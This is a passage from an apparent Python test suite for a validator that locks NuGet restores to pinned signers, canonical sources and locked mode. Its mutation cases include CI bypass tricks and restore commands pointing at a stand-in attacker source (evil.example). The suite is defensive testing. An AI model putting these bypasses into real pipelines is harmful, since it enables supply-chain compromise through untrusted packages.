                '  <trustedSigners>\n    <repository name="nuget.org" serviceIndex="https://api.nuget.org/v3/index.json">\n      <certificate fingerprint="0e5f38f57dc1bcc806d8494f4f90fbcedd988b46760709cbeec6f4219aa6157d" hashAlgorithm="SHA256" allowUntrustedRoot="false" />\n      <certificate fingerprint="5a2901d6ada3d18260b9c6dfe2133c95d74b9eef6ae0e5dc334c8454d1477df4" hashAlgorithm="SHA256" allowUntrustedRoot="false" />\n      <certificate fingerprint="1f4b311d9acc115c8dc8018b5a49e00fce6da8e2855f9f014ca6f34570bc482d" hashAlgorithm="SHA256" allowUntrustedRoot="false" />\n    </repository>\n  </trustedSigners>\n',
                "",
            ),
            "exactly one <trustedSigners>",
        )

    def test_rejects_additional_repository_signer(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                "  </trustedSigners>",
                '    <repository name="evil" serviceIndex="https://packages.invalid/v3/index.json" />\n  </trustedSigners>',
            ),
            "exactly one repository signer",
        )

    def test_rejects_author_signer(self) -> None:
        def mutate(root: Path) -> None:
            self.replace_once(
                root,
                "NuGet.Config",
                '<repository name="nuget.org" serviceIndex="https://api.nuget.org/v3/index.json">',
                '<author name="nuget.org">',
            )
            self.replace_once(root, "NuGet.Config", "</repository>", "</author>")

        self.validate_mutation(mutate, "exactly one repository signer")

    def test_rejects_noncanonical_signer_service_index(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                'serviceIndex="https://api.nuget.org/v3/index.json"',
                'serviceIndex="https://packages.invalid/v3/index.json"',
            ),
            "canonical service index",
        )

    def test_rejects_missing_repository_certificate_pin(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                '      <certificate fingerprint="1f4b311d9acc115c8dc8018b5a49e00fce6da8e2855f9f014ca6f34570bc482d" hashAlgorithm="SHA256" allowUntrustedRoot="false" />\n',
                "",
            ),
            "certificate set must exactly match",
        )

    def test_rejects_unknown_repository_certificate_pin(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                "1f4b311d9acc115c8dc8018b5a49e00fce6da8e2855f9f014ca6f34570bc482d",
                "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
            ),
            "certificate set must exactly match",
        )

    def test_rejects_duplicate_repository_certificate_pin(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                '      <certificate fingerprint="1f4b311d9acc115c8dc8018b5a49e00fce6da8e2855f9f014ca6f34570bc482d" hashAlgorithm="SHA256" allowUntrustedRoot="false" />',
                '      <certificate fingerprint="0e5f38f57dc1bcc806d8494f4f90fbcedd988b46760709cbeec6f4219aa6157d" hashAlgorithm="SHA256" allowUntrustedRoot="false" />',
            ),
            "certificate set must exactly match",
        )

    def test_rejects_repository_certificate_sha1(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                'fingerprint="0e5f38f57dc1bcc806d8494f4f90fbcedd988b46760709cbeec6f4219aa6157d" hashAlgorithm="SHA256"',
                'fingerprint="0e5f38f57dc1bcc806d8494f4f90fbcedd988b46760709cbeec6f4219aa6157d" hashAlgorithm="SHA1"',
            ),
            "certificate set must exactly match",
        )

    def test_rejects_repository_certificate_untrusted_root(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                'fingerprint="0e5f38f57dc1bcc806d8494f4f90fbcedd988b46760709cbeec6f4219aa6157d" hashAlgorithm="SHA256" allowUntrustedRoot="false"',
                'fingerprint="0e5f38f57dc1bcc806d8494f4f90fbcedd988b46760709cbeec6f4219aa6157d" hashAlgorithm="SHA256" allowUntrustedRoot="true"',
            ),
            "certificate set must exactly match",
        )

    def test_rejects_repository_signer_owners_wildcard(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                'serviceIndex="https://api.nuget.org/v3/index.json"',
                'serviceIndex="https://api.nuget.org/v3/index.json" owners="*"',
            ),
            "no owners wildcard",
        )

    def test_rejects_inherited_or_additional_package_source(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                '<packageSources>\n    <clear />\n    <add key="nuget.org"',
                '<packageSources>\n    <add key="internal" value="https://packages.invalid/v3/index.json" />\n    <add key="nuget.org"',
            ),
            "clear inherited values",
        )

    def test_rejects_non_https_or_noncanonical_source(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                '<add key="nuget.org" value="https://api.nuget.org/v3/index.json" protocolVersion="3" />',
                '<add key="nuget.org" value="http://mirror.invalid/v3/index.json" protocolVersion="3" />',
            ),
            "canonical HTTPS",
        )

    def test_rejects_mapping_that_does_not_cover_every_package(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                '<package pattern="*" />',
                '<package pattern="CodingAgent.*" />',
            ),
            "every package ID",
        )

    def test_rejects_repository_package_source_credentials(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "NuGet.Config",
                "</configuration>",
                "  <packageSourceCredentials />\n</configuration>",
            ),
            "credentials or fallback folders",
        )

    def test_rejects_missing_solution_lock_file(self) -> None:
        def mutate(root: Path) -> None:
            (root / "src/CodingAgent.Api/packages.lock.json").unlink()

        self.validate_mutation(mutate, "missing lock files")

    def test_rejects_unlocked_restore_command(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "dotnet restore CodingAgent.slnx --nologo",
            ),
            "exactly one --locked-mode",
        )

    def test_rejects_source_override_in_production_workflow(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode --source https://mirror.invalid/v3/index.json",
            ),
            "forbidden restore override",
        )

    def test_rejects_untrusted_restore_in_release_workflow(self) -> None:
        def mutate(root: Path) -> None:
            workflow = root / ".github/workflows/release-image.yml"
            source = workflow.read_text(encoding="utf-8")
            old = "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode"
            if source.count(old) != 2:
                raise AssertionError("Release restore mutation precondition failed.")
            workflow.write_text(
                source.replace(
                    old,
                    old + " --source https://mirror.invalid/v3/index.json",
                    1,
                ),
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(
            mutate,
            "release-image.yml.*forbidden restore override",
        )

    def test_rejects_force_evaluate_lock_bypass(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "--nologo --configfile NuGet.Config --locked-mode",
                "--nologo --configfile NuGet.Config --locked-mode --force-evaluate",
            ),
            "forbidden restore override",
        )

    def test_rejects_msbuild_locked_mode_disable(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode -p:RestoreLockedMode=false",
            ),
            "forbidden command-line lock policy override",
        )

    def test_rejects_restore_audit_disable(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode -p:NuGetAudit=false",
            ),
            "forbidden restore override",
        )

    def test_rejects_restore_without_explicit_configfile(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                " --configfile NuGet.Config",
                "",
            ),
            "exactly --configfile NuGet.Config",
        )

    def test_rejects_release_restore_without_adjacent_validator(self) -> None:
        def mutate(root: Path) -> None:
            workflow = root / ".github/workflows/release-image.yml"
            source = workflow.read_text(encoding="utf-8")
            block = (
                "      - name: Validate NuGet restore invocation boundary\n"
                f"        run: {boundary.VALIDATOR_COMMAND}\n\n"
            )
            if source.count(block) != 2:
                raise AssertionError("Release validator mutation precondition failed.")
            workflow.write_text(source.replace(block, "", 1), encoding="utf-8", newline="\n")

        self.validate_mutation(mutate, "fresh NuGet cache preflight")

    def test_rejects_production_build_implicit_restore(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --nologo -warnaserror",
            ),
            "must disable implicit restore",
        )

    def test_rejects_release_multiline_build_implicit_restore(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/release-image.yml",
                "dotnet build tests/CodingAgent.IntegrationTests/CodingAgent.IntegrationTests.csproj\n          --configuration Release\n          --no-restore",
                "dotnet build tests/CodingAgent.IntegrationTests/CodingAgent.IntegrationTests.csproj\n          --configuration Release",
            ),
            "must disable implicit restore",
        )

    def test_rejects_evaluation_publish_implicit_restore(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet publish tools/CodingAgent.Evaluation/CodingAgent.Evaluation.csproj \\\n            --configuration Release \\\n            --no-build \\\n            --no-restore",
                "dotnet publish tools/CodingAgent.Evaluation/CodingAgent.Evaluation.csproj \\\n            --configuration Release \\\n            --no-build",
            ),
            "must disable implicit restore",
        )

    def test_rejects_application_docker_publish_implicit_restore(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile",
                "dotnet publish src/CodingAgent.Api/CodingAgent.Api.csproj \\\n    --configuration Release \\\n    --no-restore",
                "dotnet publish src/CodingAgent.Api/CodingAgent.Api.csproj \\\n    --configuration Release",
            ),
            "must disable implicit restore",
        )

    def test_rejects_single_line_docker_publish_implicit_restore(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                " --configuration Release     --no-restore     --output /out",
                " --configuration Release     --output /out",
            ),
            "must disable implicit restore",
        )

    def test_rejects_restore_enabling_override_on_build(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --force --nologo -warnaserror",
            ),
            "restore-enabling override",
        )

    def test_rejects_implicit_restore_in_yaml_workflow_extension(self) -> None:
        def mutate(root: Path) -> None:
            workflow = root / ".github/workflows/implicit-restore-bypass.yaml"
            workflow.write_text(
                "name: bypass\non: workflow_dispatch\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: dotnet build CodingAgent.slnx\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "must disable implicit restore")

    def test_rejects_decoy_no_restore_after_shell_operator(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --nologo -warnaserror && echo --no-restore",
            ),
            "must disable implicit restore",
        )

    def test_rejects_decoy_after_compact_and_operator(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --nologo -warnaserror&&echo --no-restore",
            ),
            "must disable implicit restore",
        )

    def test_rejects_decoy_after_compact_or_operator(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --nologo -warnaserror||echo --no-restore",
            ),
            "must disable implicit restore",
        )

    def test_rejects_decoy_after_compact_semicolon_operator(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --nologo -warnaserror;echo --no-restore",
            ),
            "must disable implicit restore",
        )

    def test_rejects_decoy_after_compact_pipe_operator(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --nologo -warnaserror|echo --no-restore",
            ),
            "must disable implicit restore",
        )

    def test_rejects_decoy_after_compact_background_operator(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --nologo -warnaserror&echo --no-restore",
            ),
            "must disable implicit restore",
        )

    def test_rejects_no_restore_substring_inside_larger_quoted_argument(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                'dotnet build CodingAgent.slnx --configuration Release --property:Message="x; --no-restore " --nologo -warnaserror',
            ),
            "must disable implicit restore",
        )

    def test_rejects_restore_in_combined_msbuild_target_list(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                'dotnet build CodingAgent.slnx --configuration Release --no-restore "/t:Build;Restore" --nologo -warnaserror',
            ),
            "restore-enabling override",
        )

    def test_rejects_restore_in_combined_msbuild_property_list(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                'dotnet build CodingAgent.slnx --configuration Release --no-restore "-p:Restore=true;ContinuousIntegrationBuild=true" --nologo -warnaserror',
            ),
            "restore-enabling override",
        )

    def test_accepts_exact_quoted_no_restore_argv_token(self) -> None:
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            self.create_fixture(root)
            self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                'dotnet build CodingAgent.slnx --configuration Release "--no-restore" --nologo -warnaserror',
            )
            summary = boundary.validate(root)
            self.assertEqual(28, summary.implicit_restore_disabled_commands)

    def test_accepts_quoted_hash_argument_before_no_restore(self) -> None:
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            self.create_fixture(root)
            self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                'dotnet build CodingAgent.slnx --configuration Release --property:Tag="#release" --no-restore --nologo -warnaserror',
            )
            summary = boundary.validate(root)
            self.assertEqual(28, summary.implicit_restore_disabled_commands)

    def test_rejects_malformed_shell_quoting(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                'dotnet build CodingAgent.slnx --configuration Release "--no-restore --nologo -warnaserror',
            ),
            "malformed shell quoting",
        )

    def test_rejects_quoted_explicit_restore_verb_bypass(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                'dotnet "restore" CodingAgent.slnx',
            ),
            "explicit restore must use exactly one --locked-mode argv token",
        )

    def test_rejects_quoted_dotnet_executable_restore_bypass(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                '"dotnet" restore CodingAgent.slnx',
            ),
            "explicit restore must use exactly one --locked-mode argv token",
        )

    def test_rejects_escaped_explicit_restore_verb_bypass(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                r"dotnet re\store CodingAgent.slnx",
            ),
            "explicit restore must use exactly one --locked-mode argv token",
        )

    def test_rejects_line_continued_explicit_restore_verb_bypass(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "run: dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "run: dotnet \\\n          restore CodingAgent.slnx",
            ),
            "explicit restore must use exactly one --locked-mode argv token",
        )

    def test_rejects_explicit_restore_flags_decoy_after_operator(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "dotnet restore CodingAgent.slnx && echo --locked-mode --configfile NuGet.Config",
            ),
            "explicit restore must use exactly one --locked-mode argv token",
        )

    def test_rejects_explicit_restore_flags_decoy_in_comment(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "dotnet restore CodingAgent.slnx # --locked-mode --configfile NuGet.Config",
            ),
            "explicit restore must use exactly one --locked-mode argv token",
        )

    def test_rejects_second_insecure_explicit_restore_on_same_line(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode --no-http-cache",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode --no-http-cache && dotnet restore CodingAgent.slnx",
            ),
            "explicit restore must use exactly one --locked-mode argv token",
        )

    def test_rejects_quoted_explicit_restore_property_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                'dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode "-p:RestoreSources=https://evil.example/v3/index.json"',
            ),
            "forbidden restore override",
        )

    def test_rejects_malformed_explicit_restore_quoting(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                'dotnet restore CodingAgent.slnx --nologo --configfile "NuGet.Config --locked-mode',
            ),
            "malformed shell quoting",
        )

    def test_rejects_indirect_explicit_restore_verb(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                'RESTORE_VERB=restore; dotnet "$RESTORE_VERB" CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode',
            ),
            "indirect dotnet verb",
        )

    def test_accepts_exact_quoted_explicit_restore_argv_tokens(self) -> None:
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            self.create_fixture(root)
            self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                '"dotnet" "restore" CodingAgent.slnx --nologo "--configfile" "NuGet.Config" "--locked-mode"',
            )
            summary = boundary.validate(root)
            self.assertEqual(12, summary.restore_commands)
    def test_rejects_unsafe_explicit_restore_through_full_path_executables(self) -> None:
        invocations = (
            "/usr/bin/dotnet restore CodingAgent.slnx",
            '"/usr/bin/dotnet" "restore" CodingAgent.slnx',
            "./dotnet restore CodingAgent.slnx",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                self.validate_mutation(
                    lambda root, replacement=invocation: self.replace_once(
                        root,
                        ".github/workflows/publish-evaluation-fixture-registry.yml",
                        "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                        replacement,
                    ),
                    "explicit restore must use exactly one --locked-mode argv token",
                )

    def test_rejects_shell_wrapped_dotnet_invocations_fail_closed(self) -> None:
        invocations = (
            "command dotnet restore CodingAgent.slnx",
            "exec dotnet restore CodingAgent.slnx",
            "env dotnet restore CodingAgent.slnx",
            "env FOO=bar dotnet restore CodingAgent.slnx",
            "sudo dotnet restore CodingAgent.slnx",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                self.validate_mutation(
                    lambda root, replacement=invocation: self.replace_once(
                        root,
                        ".github/workflows/publish-evaluation-fixture-registry.yml",
                        "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                        replacement,
                    ),
                    "unsupported dotnet invocation wrapper",
                )

    def test_rejects_shell_wrapped_indirect_dotnet_verb(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                'command dotnet "$RESTORE_VERB" CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode',
            ),
            "unsupported dotnet invocation wrapper",
        )

    def test_accepts_exact_docker_run_network_none_dotnet_position(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN --network=none dotnet publish CodingAgent.slnx --no-restore",
        )
        self.assertEqual([(1, "publish", "dotnet publish CodingAgent.slnx --no-restore")], commands)

    def test_rejects_docker_run_network_host_dotnet_position(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical dotnet command position",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN --network=host dotnet publish CodingAgent.slnx --no-restore",
            )

    def test_rejects_network_none_docker_publish_implicit_restore(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile",
                "    --no-restore \\\n    --output /out",
                "    --output /out",
            ),
            "must disable implicit restore",
        )

    def test_rejects_noncanonical_dotnet_positions_with_restore_capable_verbs(self) -> None:
        invocations = (
            "time dotnet restore CodingAgent.slnx",
            "nice dotnet build CodingAgent.slnx --no-restore",
            "nohup dotnet test CodingAgent.slnx --no-restore",
            "timeout 30 dotnet publish CodingAgent.slnx --no-restore",
            "custom_wrapper dotnet pack CodingAgent.slnx --no-restore",
            "echo ok && time dotnet restore CodingAgent.slnx",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                with self.assertRaisesRegex(
                    boundary.NuGetRestoreBoundaryError,
                    "noncanonical dotnet command position",
                ):
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation)

    def test_rejects_multiline_noncanonical_dotnet_position(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical dotnet command position",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN time dotnet \\\n    restore CodingAgent.slnx",
            )
    def test_rejects_noncanonical_dotnet_position_with_indirect_verb(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical dotnet command position",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                'RUN time dotnet "$RESTORE_VERB" CodingAgent.slnx',
            )

    def test_rejects_indirect_dotnet_executable_identity(self) -> None:
        invocations = (
            'RUN "$DOTNET" restore CodingAgent.slnx',
            'RUN "${DOTNET}" build CodingAgent.slnx --no-restore',
            'RUN %DOTNET% test CodingAgent.slnx --no-restore',
            'RUN $env:DOTNET publish CodingAgent.slnx --no-restore',
            'RUN $RESTORE_HOST restore CodingAgent.slnx',
            'RUN "$TOOL" "$VERB" CodingAgent.slnx',
            'RUN `command -v dotnet` pack CodingAgent.slnx --no-restore',
            'RUN "$(command -v dotnet)" run CodingAgent.slnx --no-restore',
            'RUN $(command -v dotnet) format CodingAgent.slnx --no-restore',
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                with self.assertRaisesRegex(
                    boundary.NuGetRestoreBoundaryError,
                    "indirect executable identity",
                ):
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation)

    def test_rejects_indirect_executable_after_literal_restore_decoy(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect executable identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                'RUN dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config '
                '--locked-mode && "$DOTNET" restore CodingAgent.slnx '
                '--source https://evil.example/v3/index.json',
            )

    def test_rejects_wrapped_indirect_executable_identity(self) -> None:
        invocations = (
            'RUN time "$DOTNET" restore CodingAgent.slnx',
            'RUN custom-wrapper "${DOTNET}" "$RESTORE_VERB" CodingAgent.slnx',
            'RUN time \
    "$DOTNET" restore CodingAgent.slnx',
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                with self.assertRaisesRegex(
                    boundary.NuGetRestoreBoundaryError,
                    "indirect executable identity",
                ):
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation)

    def test_rejects_multiline_indirect_executable_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect executable identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                'RUN "$DOTNET" \
    restore CodingAgent.slnx',
            )

    def test_rejects_continued_indirect_executable_in_command_or_launcher_position(self) -> None:
        invocations = (
            """RUN \\
    $CLI restore CodingAgent.slnx""",
            """RUN env \\
    "$CLI" restore CodingAgent.slnx""",
            """RUN timeout 30 \\
    $CLI build CodingAgent.slnx --no-restore""",
            """RUN docker run image \\
    $CLI pack CodingAgent.slnx --no-restore""",
            """RUN \\
    %CLI% test CodingAgent.slnx --no-restore""",
            """RUN \\
    $env:CLI publish CodingAgent.slnx --no-restore""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                with self.assertRaisesRegex(
                    boundary.NuGetRestoreBoundaryError,
                    "indirect executable identity",
                ):
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation)

    def test_rejects_continued_indirect_executable_after_container_execution_launcher(self) -> None:
        invocations = (
            """RUN docker exec app \\
    $CLI restore CodingAgent.slnx""",
            """RUN podman exec app \\
    "$CLI" build CodingAgent.slnx --no-restore""",
            """RUN nerdctl run image \\
    $CLI test CodingAgent.slnx --no-restore""",
            """RUN nerdctl exec app \\
    $CLI publish CodingAgent.slnx --no-restore""",
            """RUN kubectl exec pod -- \\
    $CLI pack CodingAgent.slnx --no-restore""",
            """RUN oc exec pod -- \\
    $CLI format CodingAgent.slnx --no-restore""",
            """RUN crictl exec container \\
    $CLI restore CodingAgent.slnx""",
            """RUN buildah run container \\
    $CLI build CodingAgent.slnx --no-restore""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                with self.assertRaisesRegex(
                    boundary.NuGetRestoreBoundaryError,
                    "indirect executable identity",
                ):
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation)

    def test_rejects_continued_indirect_executable_after_process_context_launcher(self) -> None:
        invocations = (
            """RUN chroot /rootfs \\
    $CLI restore CodingAgent.slnx""",
            """RUN setpriv --reuid=1000 \\
    $CLI build CodingAgent.slnx --no-restore""",
            """RUN unshare --mount \\
    $CLI test CodingAgent.slnx --no-restore""",
            """RUN setsid \\
    $CLI publish CodingAgent.slnx --no-restore""",
            """RUN stdbuf -oL \\
    $CLI pack CodingAgent.slnx --no-restore""",
            """RUN ionice -c 3 \\
    $CLI restore CodingAgent.slnx""",
            """RUN prlimit --nofile=1024 \\
    $CLI restore CodingAgent.slnx""",
            """RUN numactl --cpunodebind=0 \\
    $CLI format CodingAgent.slnx --no-restore""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                with self.assertRaisesRegex(
                    boundary.NuGetRestoreBoundaryError,
                    "indirect executable identity",
                ):
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation)

    def test_allows_continued_indirect_data_after_nonlauncher_utility(self) -> None:
        invocations = (
            """RUN install -m 0755 \\
    "$SOURCE" \\
    restore""",
            """RUN cp \\
    "$SOURCE" \\
    build""",
            """RUN printf '%s\\n' \\
    "$VALUE" \\
    publish""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                self.assertEqual(
                    [],
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation),
                )

    def test_rejects_continued_indirect_executable_after_privilege_or_init_launcher(self) -> None:
        invocations = (
            """RUN doas -u build \\
    $CLI restore CodingAgent.slnx""",
            """RUN runuser -u build -- \\
    $CLI build CodingAgent.slnx --no-restore""",
            """RUN systemd-run --scope \\
    $CLI test CodingAgent.slnx --no-restore""",
            """RUN tini -- \\
    $CLI publish CodingAgent.slnx --no-restore""",
            """RUN dumb-init -- \\
    $CLI pack CodingAgent.slnx --no-restore""",
            """RUN chpst -u build \\
    $CLI restore CodingAgent.slnx""",
